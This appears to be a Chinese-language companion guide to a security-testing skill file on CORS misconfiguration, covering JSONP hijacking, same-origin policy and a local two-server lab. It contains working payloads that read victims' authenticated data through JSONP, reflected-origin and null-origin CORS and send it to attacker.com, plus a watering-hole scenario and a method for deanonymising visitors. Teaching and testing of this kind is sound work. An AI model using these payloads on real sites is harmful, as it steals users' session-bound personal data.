# CORS 配置错误 — 扩展场景

> [SKILL.md](./SKILL.md) 的配套文档。包含 JSONP 劫持、同源策略深入剖析以及真实世界的利用模式。
## 1. JSONP 劫持 — 完整攻击场景

### 机制

JSONP（JSON with Padding）把 JSON 数据包裹在函数调用中，从而借助 `<script>` 标签实现跨源数据访问。如果 JSONP 端点返回敏感数据且未校验 Referer/Origin：

```html
<!-- 攻击者页面： -->
<script>
function stolen(data) {
    // data 包含受害者的敏感信息
    fetch('https://attacker.com/collect', {
        method: 'POST',
        body: JSON.stringify(data)
    });
}
</script>
<script src="https://target.com/api/userinfo?callback=stolen"></script>
<!-- 受害者浏览器会发送 cookie → 已认证请求 → JSONP 返回 stolen({"name":"victim","email":"..."}) -->
```

### 通过 JSONP 的水坑攻击

```text
1. 攻击者攻陷或创建一个热门网站（水坑）
2. 嵌入指向目标站点的 JSONP 请求：
   <script src="https://social-site.com/api/profile?callback=exfil"></script>
   <script src="https://bank-site.com/api/account?callback=exfil"></script>
3. 当受害者访问该水坑时：
   → 浏览器向 social-site 和 bank-site 发送已认证请求
   → JSONP 响应中包含受害者数据
   → exfil() 函数把数据发送给攻击者
```

### 通过 JSONP 的蜜罐去匿名化

安全团队利用 JSONP 来识别匿名访问者：

```html
<!-- 蜜罐页面引入来自社交平台的 JSONP： -->
<script src="https://weibo.com/api/user?callback=identify"></script>
<script src="https://github.com/api/user?callback=identify"></script>
<!-- 若访问者已登录 → JSONP 返回其资料 → 完成去匿名化 -->
```## 2. 同源策略 — 深入剖析

### 定义

两个 URL 当且仅当协议、主机名和端口全部一致时才属于同源：

| URL A | URL B | 是否同源？ | 原因 |
|---|---|---|---|
| `http://a.com/p1` | `http://a.com/p2` | 是 | 协议、主机、端口相同 |
| `http://a.com` | `https://a.com` | 否 | 协议不同 |
| `http://a.com` | `http://b.com` | 否 | 主机名不同 |
| `http://a.com` | `http://a.com:8080` | 否 | 端口不同 |
| `http://a.com` | `http://sub.a.com` | 否 | 主机名不同 |

### document.domain 放宽

两个页面都可以设置 `document.domain = "a.com"` 来启用跨子域通信：

```javascript
// 在 sub1.a.com 上：
document.domain = "a.com";
// 在 sub2.a.com 上：
document.domain = "a.com";
// 现在两者可以互相访问对方的 DOM
```

**安全风险**：如果任一子域存在 XSS，它就可以设置 `document.domain` 并访问其他做了同样设置的所有子域。
## 3. CORS 与 JSONP — 技术对比

| 方面 | JSONP | CORS |
|---|---|---|
| 机制 | `<script>` 标签、回调函数 | `Access-Control-Allow-Origin` 响应头 |
| HTTP 方法 | 仅 GET | 任意方法（非简单请求需预检） |
| 数据格式 | 包裹在函数调用中 | 原生 JSON/XML 等 |
| 错误处理 | 无（脚本要么加载成功要么失败） | 有（fetch API 能捕获错误） |
| 安全控制 | Referer/回调校验 | Origin 头 + 服务端白名单 |
| 浏览器支持 | 全部（含旧版） | 现代浏览器（IE10+） |
| 凭据处理 | 总是发送 cookie | 仅在 `credentials: include` 且服务端允许时发送 |

**迁移路径**：用恰当的 CORS 配置替换 JSONP 端点。
## 4. CORS 利用载荷

### 读取已认证数据（反射 Origin）

```javascript
// 若服务端在 Access-Control-Allow-Origin 中反射任意 Origin：
fetch('https://target.com/api/sensitive-data', {
    credentials: 'include'  // 发送 cookie
})
.then(r => r.json())
.then(data => {
    // 外带：
    fetch('https://attacker.com/collect', {
        method: 'POST',
        body: JSON.stringify(data)
    });
});
```

### Null Origin 利用（sandbox）

```html
<!-- 通过 sandbox 化的 iframe 构造 null origin： -->
<iframe sandbox="allow-scripts allow-forms" srcdoc="
<script>
fetch('https://target.com/api/data', {credentials:'include'})
.then(r=>r.text())
.then(d=>fetch('https://attacker.com/c?d='+btoa(d)));
</script>
"></iframe>
<!-- 发出的 Origin 头为：null -->
<!-- 若服务端允许 Access-Control-Allow-Origin: null → 可利用 -->
```## 5. 双站点攻击实验环境模式

用两个本地服务器测试 JSONP 劫持或 CORS：

```text
服务器 A（目标）：localhost:8981 — 登录页、带 JSONP 的已认证 API
服务器 B（攻击者）：localhost:8982 — 托管含 JSONP/CORS 利用的攻击页

攻击流程：
1. 受害者登录服务器 A（获得会话 cookie）
2. 受害者访问服务器 B（攻击者页面）
3. 服务器 B 的页面中引入 <script src="http://localhost:8981/api/userinfo?callback=steal">
4. 浏览器发送服务器 A 的 cookie → 返回已认证的 JSONP 响应
5. 服务器 B 上的 steal() 函数捕获数据

注意：若测试环境不是 localhost，请相应修改攻击页中的目标 URL。
```
